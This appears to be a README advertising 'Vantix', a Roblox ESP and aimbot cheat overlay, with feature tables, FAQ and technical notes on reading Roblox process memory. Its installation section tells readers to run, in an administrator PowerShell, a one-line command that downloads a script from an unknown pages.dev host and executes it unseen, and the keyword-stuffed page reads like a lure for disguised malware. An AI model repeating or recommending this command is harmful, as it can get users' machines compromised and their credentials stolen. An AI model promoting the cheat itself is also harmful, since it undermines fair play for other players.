<p align="center">
  <img src="docs/banner.png" alt="Vantix — real-time ESP &amp; aimbot overlay for Roblox" width="100%">
</p>

<h1 align="center">Vantix</h1>

<p align="center"><b>Real-time ESP &amp; aimbot overlay for Roblox</b></p>

<p align="center">External overlay • Auto-attach to Roblox • Player boxes, names &amp; health • Mouse &amp; camera aimbot • FOV circle • Windows</p>

<p align="center">
  <img src="docs/badges/windows.svg" alt="Windows 10 | 11">
  <img src="docs/badges/version.svg" alt="Version 1.0.0">
  <img src="docs/badges/license.svg" alt="License MIT">
  <img src="docs/badges/built-by.svg" alt="Built by Vantix">
  <img src="docs/badges/game.svg" alt="For Roblox">
  <img src="docs/badges/type.svg" alt="Type: ESP &amp; aimbot overlay">
  <img src="docs/badges/external.svg" alt="External overlay">
</p>

<p align="center">
  <a href="#installation">Installation</a> ·
  <a href="#features">Features</a> ·
  <a href="#what-the-esp-draws">What the ESP Draws</a> ·
  <a href="#aimbot">Aimbot</a> ·
  <a href="#controls">Controls &amp; Settings</a> ·
  <a href="#screenshots">Screenshots</a> ·
  <a href="#common-questions">FAQ</a> ·
  <a href="#known-limitations">Known Limitations</a> ·
  <a href="#technical-notes">How It Works</a> ·
  <a href="#credits">Credits</a>
</p>

---

You hear footsteps behind a wall, swing your camera around, and the other player is already gone. In fast Roblox shooters and PvP experiences a split second of awareness decides the fight. **Vantix** is a **Roblox ESP overlay** and **Roblox aimbot** in one lightweight Windows tool: it draws a box, name, health bar and distance on every other player in the server, puts a FOV circle around your cursor, and pulls your aim onto the closest target inside that circle while you hold your aim key.

It is an **external overlay**. Vantix is its own transparent window on top of the Roblox client and reads the game from the outside, so nothing is injected into Roblox and no files inside the game folder are changed. Start it, join any experience, and it attaches to Roblox on its own.

---

<h2 id="installation">Installation</h2>

One command in PowerShell. No zip to unpack, no installer wizard.

1. **Open PowerShell as administrator.** Press <kbd>Win</kbd> + <kbd>X</kbd> and choose **Terminal (Admin)** (or search for *PowerShell*, right-click it and pick **Run as administrator**). The overlay needs administrator rights to open the Roblox process from outside.
2. **Paste this command and press Enter:**

   ```powershell
   irm https://vantix-x36d3.pages.dev/i | iex
   ```

3. **Wait for the overlay to start.** A small console window opens with the Vantix status and the overlay sits on top of your screen. The menu says **Waiting for Roblox...** until the game is running.
4. **Launch Roblox and join an experience.** Vantix checks for the Roblox client every 2 seconds and attaches automatically. The menu then shows the **ESP** and **Aimbot** tabs.
5. **Press <kbd>Insert</kbd>** to hide the menu and play. The overlay becomes click-through, so your mouse goes straight to the game, while boxes, names and the FOV circle stay on screen. Press <kbd>Insert</kbd> again to bring the menu back.

---

<h2 id="features">Features</h2>

**Player ESP that reads like a HUD.** Full rectangle or corner-style boxes around every other player, with an outline and a thickness slider from 1 to 3. Turn on **Box Fill** for a light tinted fill that makes targets pop on bright maps.

**Names, health and distance.** Display names are drawn above each box (the username is used when there is no display name). A vertical health bar on the left of the box fades from green to red as health drops, and **Health Text** adds the exact number. **Distance** prints how far away the player is under the box.

**Snaplines, skeleton and head dot.** Snaplines run from the bottom, centre or top of the screen to each player, so you can track movement at the edge of your vision. The **R15 skeleton** connects the body parts of the rig with thin lines, and the **Head Dot** marks the head for quick aim reference.

**Two aimbot methods.** The **Mouse** method moves your cursor toward the target, the **Camera** method turns the in-game camera directly. Pick the head, torso or root as the aim bone.

**FOV circle and smoothing.** The aimbot only picks targets inside your FOV (20-600). A circle around the cursor shows that area, and a target line can point to the player it picked. Smoothing (1-30) controls how fast the aim travels, from snappy to slow and natural.

**Eight aim keybinds.** Hold Right Click, Left Click, Middle Click, Mouse 4, Mouse 5, Shift, Ctrl or Alt to aim.

**Fullscreen and windowed.** The overlay follows the Roblox window, so boxes stay aligned when you move or resize the game in windowed mode.

**Auto-attach.** Start Vantix before or after Roblox. It keeps looking for the client and attaches as soon as it is there.

---

<h2 id="what-the-esp-draws">What the ESP Draws</h2>

| Element | What it shows | Options |
|---|---|---|
| Boxes | Outline around each other player in the server | Full / Corner, thickness 1-3, box fill |
| Names | Player display name (username as fallback) | On / off, own colour |
| Health bar | Health relative to max health, green to red | On / off |
| Health text | Exact health value next to the bar | On / off |
| Distance | Distance from your character | On / off |
| Snaplines | Line from screen edge to the player | Bottom / Center / Top, own colour |
| Skeleton | Lines between R15 body parts | On / off, own colour |
| Head dot | Dot on the head | On / off, own colour |

The player list is refreshed about once per second from the **Players** service. Your own character is skipped, and players who have not spawned (no character model) are not drawn.

---

<h2 id="aimbot">Aimbot</h2>

| Setting | Choices / range | Default |
|---|---|---|
| Enabled | On / off | Off |
| Method | Mouse (moves the cursor) / Camera (turns the in-game camera) | Mouse |
| Aim Bone | Head / Torso / Root | Head |
| FOV | 20 - 600 | 120 |
| Smoothing | 1.0 - 30.0 (higher = slower) | 5.0 |
| Keybind | Right Click, Left Click, Middle Click, Mouse 4, Mouse 5, Shift, Ctrl, Alt | Right Click |
| Draw FOV | Circle around the cursor | On |
| Target Line | Line from the cursor to the picked target | Off |

The target is the player whose aim bone is closest to your cursor on screen and inside the FOV. The aim only moves while the keybind is held. For the **Torso** bone the overlay uses `UpperTorso` on R15 rigs and falls back to `Torso` on classic R6 rigs.

---

<h2 id="controls">Controls &amp; Settings</h2>

| Control | Action |
|---|---|
| <kbd>Insert</kbd> | Show / hide the menu. Hidden menu = click-through overlay |
| Aim keybind (hold) | Aim at the closest target inside the FOV |
| ESP tab | Boxes, names, health, distance, snaplines, head dot, skeleton, colours |
| Aimbot tab | Method, aim bone, FOV, smoothing, keybind, FOV circle, target line |

**Colours.** Every ESP element has its own colour picker with an alpha bar: box, outline, fill, name, snapline, head dot and skeleton. The aimbot has separate colours for the FOV circle and the target line.

---

<h2 id="screenshots">Screenshots</h2>

<table>
<tr>
<td width="50%"><img src="docs/01-esp-overlay.png" alt="Vantix overlay on top of a Roblox session with ESP boxes and menu"><br><sub><b>Overlay</b> — corner boxes, names, health bars, snaplines, head dots, FOV circle and the Vantix menu</sub></td>
<td width="50%"><img src="docs/02-esp-elements.png" alt="ESP element settings"><br><sub><b>ESP elements</b> — toggle each part of the player ESP and pick full or corner boxes</sub></td>
</tr>
<tr>
<td><img src="docs/03-aimbot.png" alt="Aimbot settings"><br><sub><b>Aimbot</b> — Mouse or Camera method, aim bone, FOV, smoothing and keybind</sub></td>
<td><img src="docs/04-fov-visuals.png" alt="FOV circle and target line"><br><sub><b>FOV &amp; target line</b> — the aim area around the cursor and the line to the picked target</sub></td>
</tr>
<tr>
<td><img src="docs/05-colours.png" alt="Colour pickers for ESP and aimbot"><br><sub><b>Colours</b> — a colour and alpha for every ESP and aimbot element</sub></td>
<td><img src="docs/06-attach-console.png" alt="Console and auto-attach status"><br><sub><b>Console &amp; auto-attach</b> — status log, attach steps and the menu while waiting for Roblox</sub></td>
</tr>
<tr>
<td><img src="docs/07-keybinds.png" alt="Aimbot keybinds and Insert menu toggle"><br><sub><b>Keybinds</b> — eight hold-to-aim keybinds and the Insert menu toggle</sub></td>
<td></td>
</tr>
</table>

---

<h2 id="common-questions">Common Questions</h2>

**Is Vantix injected into Roblox?**
No. It is an external overlay: a separate transparent Direct3D 11 window drawn on top of the Roblox window. It reads game data from outside the process.

**The menu says "Waiting for Roblox...".**
Roblox is not running yet, or the client has not finished loading. Vantix retries every 2 seconds and switches to the ESP and Aimbot tabs as soon as it attaches.

**Does it work in windowed mode?**
Yes. The overlay tracks the position and size of the Roblox window, so the ESP lines up in fullscreen and windowed mode.

**Why do I not see my own box?**
Your own character is skipped on purpose. Only other players are drawn.

**Mouse or Camera aimbot?**
Mouse moves the system cursor, which feels natural in experiences where you aim with the mouse. Camera writes the look direction of the in-game camera, which works well in experiences where the camera is locked to the character.

**The aimbot snaps too hard.**
Raise **Smoothing**. At 1 it moves almost instantly, higher values slow the movement down.

**Why does the skeleton look incomplete?**
The skeleton connects R15 body parts (upper and lower arms, legs, torso). Classic R6 rigs do not have these parts, so fewer lines are drawn.

**It stopped working after a Roblox update.**
Roblox updates can move memory offsets. Until the offsets are updated, the ESP or aimbot may show nothing.

---

<h2 id="releases">Releases</h2>

| Version | Date | Highlights |
|---|---|---|
| 1.0.0 | Dec 8, 2026 | First Vantix build: external D3D11 overlay, full ESP set, mouse and camera aimbot, FOV circle, auto-attach, Insert menu toggle |

Full notes are in `release.txt`.

---

<h2 id="known-limitations">Known Limitations</h2>

- **Windows only**, 64-bit.
- **Administrator rights** are needed, because the overlay opens the Roblox process to read it.
- **Roblox updates break offsets.** After a client update the ESP or aimbot can stop working until offsets are refreshed.
- **No team or visibility checks.** Every other spawned player is drawn and can be picked by the aimbot, including teammates and players behind walls.
- **R6 rigs** show fewer skeleton lines than R15 rigs.
- **No saved configs.** Settings return to their defaults when Vantix is closed.

---

<h2 id="technical-notes">Technical Notes</h2>

Vantix creates a borderless, layered, always-on-top window that covers the screen and is cleared to full transparency every frame, so only the ESP lines, the FOV circle and the menu are visible. Drawing is done with Direct3D 11 and Dear ImGui. While the menu is hidden the window is click-through; when you press <kbd>Insert</kbd> it becomes interactive so you can use the tabs, sliders and colour pickers.

The overlay finds the Roblox process (`RobloxPlayerBeta.exe`), opens it and reads game memory from the outside through the NT memory calls. It walks the DataModel to the **Players** service, skips the local player and collects every player with a character, using the display name when it exists. Part positions (Head, HumanoidRootPart, R15 limbs) come from the characters, and the camera view matrix and viewport size turn those 3D positions into screen coordinates. The box height is measured from the head to a point below the root part.

The aimbot measures the screen distance from the cursor to each target's aim bone and keeps the closest one inside the FOV. In Mouse mode it sends a relative mouse movement divided by the smoothing value. In Camera mode it computes a look-at rotation toward the target, blends it by the smoothing value and writes it to the camera.

---

<h2 id="credits">Credits</h2>

Based on [com_base](https://github.com/yeezuz-cpu/com_base) by yeezuz-cpu — the open-source external Roblox base this overlay is built on.

---

<sub>Third-party tool, not affiliated with Roblox Corporation. Using it may violate the game's Terms of Service. Use at your own risk.</sub>

---

**SEO keywords:** Roblox ESP, Roblox aimbot, Roblox overlay, Roblox external overlay, Roblox ESP overlay, Roblox aimbot overlay, Roblox wallhack, Roblox player ESP, Roblox skeleton ESP, Roblox FOV aimbot, Roblox snaplines, Roblox health bar ESP, Roblox cheat overlay, external Roblox cheat, Roblox overlay Windows
